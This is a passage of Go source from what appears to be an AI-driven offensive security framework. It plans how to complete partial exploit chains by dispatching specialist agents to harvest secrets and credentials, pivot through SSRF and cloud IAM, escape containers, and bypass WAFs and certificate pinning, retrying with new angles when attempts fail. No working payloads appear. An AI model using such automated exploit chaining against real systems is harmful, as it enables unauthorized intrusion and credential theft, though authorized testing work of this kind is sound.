			actions = append(actions, fmt.Sprintf("%s (probe SSRF/internal pivot via web_pivot_cloud_ssrf / cloud_audit_surface / k8s_surface_audit / infra_middleware_audit)", k))
		case strings.Contains(k, "CLOUD_IAM") || strings.Contains(k, "ROLE_ESCALATION") || strings.Contains(k, "ROLE_ASSUME"):
			role = RoleRecon
			dim = dimPrivesc
			actions = append(actions, fmt.Sprintf("%s (enumerate IAM AssumeRole/PassRole & cloud storage ACLs via cloud_audit_surface / web_pivot_cloud_ssrf)", k))
		case strings.Contains(k, "K8S_CONTROL") || strings.Contains(k, "CONTAINER_ESCAPE") || strings.Contains(k, "CLUSTER"):
			role = RoleRecon
			dim = dimPrivesc
			actions = append(actions, fmt.Sprintf("%s (audit K8s API/Kubelet/etcd & container escape posture via k8s_surface_audit)", k))
		case strings.Contains(k, "MOBILE_JNI") || strings.Contains(k, "NATIVE_SO"):
			role = RoleDebuggerTriage
			dim = dimMemory
			actions = append(actions, fmt.Sprintf("%s (dissect native .so binary via forge_dissect_binary_crash / fuzz_inject_seed / fuzz_triage_crash / forge_concolic_solve_path, or pair with mobile_apk_audit)", k))
		case strings.Contains(k, "BROWSER_EXTENSION") || strings.Contains(k, "EXT_"):
			role = RoleExtensionAuditor
			dim = dimXSS
			actions = append(actions, fmt.Sprintf("%s (audit browser extension across Chromium/Edge/Firefox via ext_acquire_and_audit / ext_dynamic_probe / ext_craft_ipc_fuzz)", k))
		case strings.Contains(k, "HTTP_ENDPOINT"):
			role = RoleRecon
			dim = dimRecon
			actions = append(actions, fmt.Sprintf("%s (enumerate/verify HTTP endpoint via web_crawl_state_graph / web_crawl_spa / api_contract)", k))
		case strings.Contains(k, "WAF") || strings.Contains(k, "BYPASS") || strings.Contains(k, "CSP") || strings.Contains(k, "PINNING") || strings.Contains(k, "FILTER"):
			role = RoleBypassSpecialist
			dim = dimInjection
			actions = append(actions, fmt.Sprintf("%s (isolate blocked token/header/TLS pinning via bypass_probe_oracle / mobile_frida_hook & save bypass_record_winning)", k))
		case strings.Contains(k, "PAYLOAD") || strings.Contains(k, "POLYGLOT") || strings.Contains(k, "XSS_EXECUTION") || strings.Contains(k, "SSTI") || strings.Contains(k, "DESER"):
			role = RolePayloadCrafter
			dim = dimInjection
			actions = append(actions, fmt.Sprintf("%s (craft context-tuned PoV payload via payload_craft_adaptive + payload_transform_pipeline & verify)", k))
		case strings.Contains(k, "TOKEN") || strings.Contains(k, "SECRET") || strings.Contains(k, "CREDENTIAL") || strings.Contains(k, "AUTH"):
			if inc.GoalPrimitive.Class == ClassLateralMovement || inc.GoalPrimitive.Class == ClassPrivEsc || inc.GoalPrimitive.Class == ClassCredentialReuse {
				role = RoleExploitArchitect
				dim = dimCredReuse
				actions = append(actions, fmt.Sprintf("%s (audit JWT/auth bypass, harvest secrets via js_audit / api_recon_harvest_static / auth_request / cli_ingest_scan_output)", k))
			} else {
				role = RoleRecon
				dim = dimInfoLeak
				actions = append(actions, fmt.Sprintf("%s (enumerate secrets/tokens/configs across JS bundles, API schemas, and env leaks via js_audit / api_recon_harvest_static)", k))
			}
		default:
			actions = append(actions, fmt.Sprintf("%s (hunt prerequisite capability to unblock %s)", k, inc.GoalPrimitive.Class))
		}
	}
	if inc.GoalPrimitive.Class == ClassMemoryCorruption {
		role = RoleDebuggerTriage
		dim = dimMemory
	}
	if len(actions) == 0 {
		actions = append(actions, "prerequisite_capability")
	}
	return role, dim, strings.Join(actions, "; ")
}

// selectChainBridgePlanWithHistory selects specialist + dimension for incomplete chain,
// rotating to an untried specialist/hypothesis when earlier attempts for the same goal failed.
func selectChainBridgePlanWithHistory(inc IncompleteExploitChain, triedSpecialists map[string]bool) (SpecialistRole, string, string) {
	role, dim, plan := selectChainBridgePlan(inc)
	if len(triedSpecialists) > 0 && triedSpecialists[string(role)] {
		alternatives := []struct {
			role SpecialistRole
			dim  string
			note string
		}{
			{RoleChaining, dimAuthz, "alternative cross-domain P4->P1 exploit chaining & multi-hop escalation angle"},
			{RoleExtensionAuditor, dimXSS, "alternative multi-browser extension cross-context IPC/WAR/SW audit angle"},
			{RoleBypassSpecialist, dimInjection, "alternative WAF/parser/auth/pinning bypass angle"},
			{RolePayloadCrafter, dimInjection, "alternative adaptive payload crafting & encoding pipeline angle"},
			{RoleExploitArchitect, dimRCE, "alternative binary/heap/race-condition weaponization angle"},
			{RoleRecon, dimRecon, "alternative endpoint/JS/config discovery angle"},
			{RoleStaticResearch, dimRCE, "alternative CPG/source-sink static analysis angle"},
			{RoleFuzzer, dimInjection, "alternative stateful FuzzBrain/fuzzing angle"},
			{RoleDebuggerTriage, dimMemory, "alternative binary/concolic triage angle"},
		}
		for _, alt := range alternatives {
			if !triedSpecialists[string(alt.role)] {
				role = alt.role
				dim = alt.dim
				plan = fmt.Sprintf("%s [hypothesis pivot: %s]", plan, alt.note)
				break
			}
		}
	}
	return role, dim, plan
}

// BridgeIncompleteChains analyzes IncompleteChains on the blackboard and dispatches targeted
// gap-bridging specialist intents carrying goal_primitive_id to acquire missing prerequisites.
func BridgeIncompleteChains(ctx context.Context, pg *PrimitiveGraph, ts *db.ExplorationStore, as *db.AssetStore, taskID int64, ownerNode int64, goalID string, notify func()) (map[string]any, error) {
	if pg == nil {
		return nil, fmt.Errorf("primitive graph not initialized")
	}
	tb := GetTaskBlackboard(taskID)
	snap := tb.ComputeSnapshot(pg)
	capProf := EffectiveCapabilityProfile(taskID)
	maxBridgeAttempts := capProf.ChainBridgeAttempts
	bridgeUnlimited := capProf.IsKnobUnlimited(maxBridgeAttempts)
	if !bridgeUnlimited && maxBridgeAttempts <= 0 {
		maxBridgeAttempts = 1
	}
	stalledUnlimited := false
	if bridgeUnlimited && capProf.Protection.UnlimitedStallCutoff > 0 {
		stalledUnlimited = tb.StagnationInfo().ConsecutiveStagnantRounds >= capProf.Protection.UnlimitedStallCutoff
	}
	var existing []*db.Node
	if ts != nil {
		existing, _ = ts.ListByKind(db.KindIntent, 2000)
	}

	results := make([]map[string]any, 0)
	bridgedCount := 0
	for _, inc := range snap.IncompleteChains {
		if goalID != "" && inc.GoalPrimitive.ID != goalID {
			continue
		}
		if tb.IsChainSettled(inc.GoalPrimitive.ID) || strings.EqualFold(inc.GoalPrimitive.State, "consumed") {
			continue
		}
		missingKeys := make([]string, 0, len(inc.UnsatisfiedRequirements))
		for _, r := range inc.UnsatisfiedRequirements {
			missingKeys = append(missingKeys, fmt.Sprintf("%s:%s", strings.ToUpper(r.Type), strings.ToUpper(r.Key)))
		}
		attempts, triedRoles := chainBridgeAttemptStats(existing, inc.GoalPrimitive.ID, inc.GoalPrimitive.Name)
		role, dim, planText := selectChainBridgePlanWithHistory(inc, triedRoles)
		item := map[string]any{
			"goal_primitive_id": inc.GoalPrimitive.ID,
			"goal_class":        inc.GoalPrimitive.Class,
			"goal_name":         inc.GoalPrimitive.Name,
			"missing":           missingKeys,
			"target_specialist": role,
			"plan":              planText,
			"attempt":           attempts + 1,
		}
		if (!bridgeUnlimited && len(existing) > 0 && attempts >= maxBridgeAttempts) || stalledUnlimited {
			item["status"] = "already_attempted"
			results = append(results, item)
			continue
		}
		if ts == nil {
			item["status"] = "planned_no_store"
			results = append(results, item)
			continue
		}
		tmp := NewToolSet(ts, "blackboard-chain-bridge")
		tmp.SetTaskID(taskID)
		if as != nil {
			tmp.SetAssetStore(as, as.Companies())
		}
		tmp.SetNotify(notify)
		summary := fmt.Sprintf("半成利用链前置补齐 [%s: %s] (%s): 获取缺失前置 %s — %s",
			inc.GoalPrimitive.Class, inc.GoalPrimitive.Name, inc.GoalPrimitive.ID, strings.Join(missingKeys, ", "), planText)
		iid, created, derr := tmp.dispatchBlackboardIntentWithItem(intentItem{
			Summary:         summary,
			Dimension:       dim,
			Specialist:      string(role),
			Priority:        9,
			GoalPrimitiveID: inc.GoalPrimitive.ID,
			BridgeMissing:   missingKeys,
			Hypothesis:      fmt.Sprintf("Satisfying %s unblocks N-hop exploit chain toward %s (%s)", strings.Join(missingKeys, ","), inc.GoalPrimitive.Name, inc.GoalPrimitive.Class),
			SuccessCriteria: fmt.Sprintf("Register verified primitive yielding %s so resolve_exploit_chains promotes %s", strings.Join(missingKeys, ","), inc.GoalPrimitive.ID),
		}, inc.GoalPrimitive.AssetID, inc.GoalPrimitive.SourceNode)
		if derr != nil {
			item["status"] = "dispatch_error"
			item["error"] = derr.Error()
		} else {
			item["dispatched_intent_id"] = iid
			item["intent_created"] = created
			if created {
				item["status"] = "dispatched"
				bridgedCount++
			} else {
				item["status"] = "already_active"
			}
		}
		results = append(results, item)
	}
	if bridgedCount > 0 {
		tb.RecordAdaptationDirective(fmt.Sprintf("Dispatched %d prerequisite-hunting intent(s) to bridge incomplete N-hop exploit chains.", bridgedCount))
	}
	return map[string]any{
		"status":        "completed",
		"bridged_count": bridgedCount,
		"chains":        results,
	}, nil
}

// blackboardBridgeChains resolves unsatisfied prerequisites of IncompleteChains by dispatching targeted specialist work.
func (t *ToolSet) blackboardBridgeChains() actool.CoreTool {
	return writeTool(
		"blackboard_bridge_chains",
		"Analyze incomplete multi-stage exploit chains on the blackboard and automatically dispatch prerequisite-hunting specialist tasks (info leaks, KASLR resolution, internal SSRF/cloud pivots, or credential harvesting) to unblock full N-hop chains.",
		map[string]any{
			"type": "object",
			"properties": map[string]any{
				"goal_id": map[string]any{
					"type":        "string",
					"description": "Optional specific incomplete goal primitive ID to bridge; omit to bridge all actionable incomplete chains.",
				},
			},
		},
		func(ctx context.Context, input json.RawMessage) (actool.Result, error) {
			var in struct {
				GoalID string `json:"goal_id"`
			}
			_ = json.Unmarshal(input, &in)
			res, err := BridgeIncompleteChains(ctx, t.PrimitiveGraph(), t.ts, t.as, t.taskID, t.ownerNode, strings.TrimSpace(in.GoalID), t.notify)
			if err != nil {
				return jsonResult(map[string]any{"error": err.Error()})
			}
			return jsonResult(res)
		},
	)
}
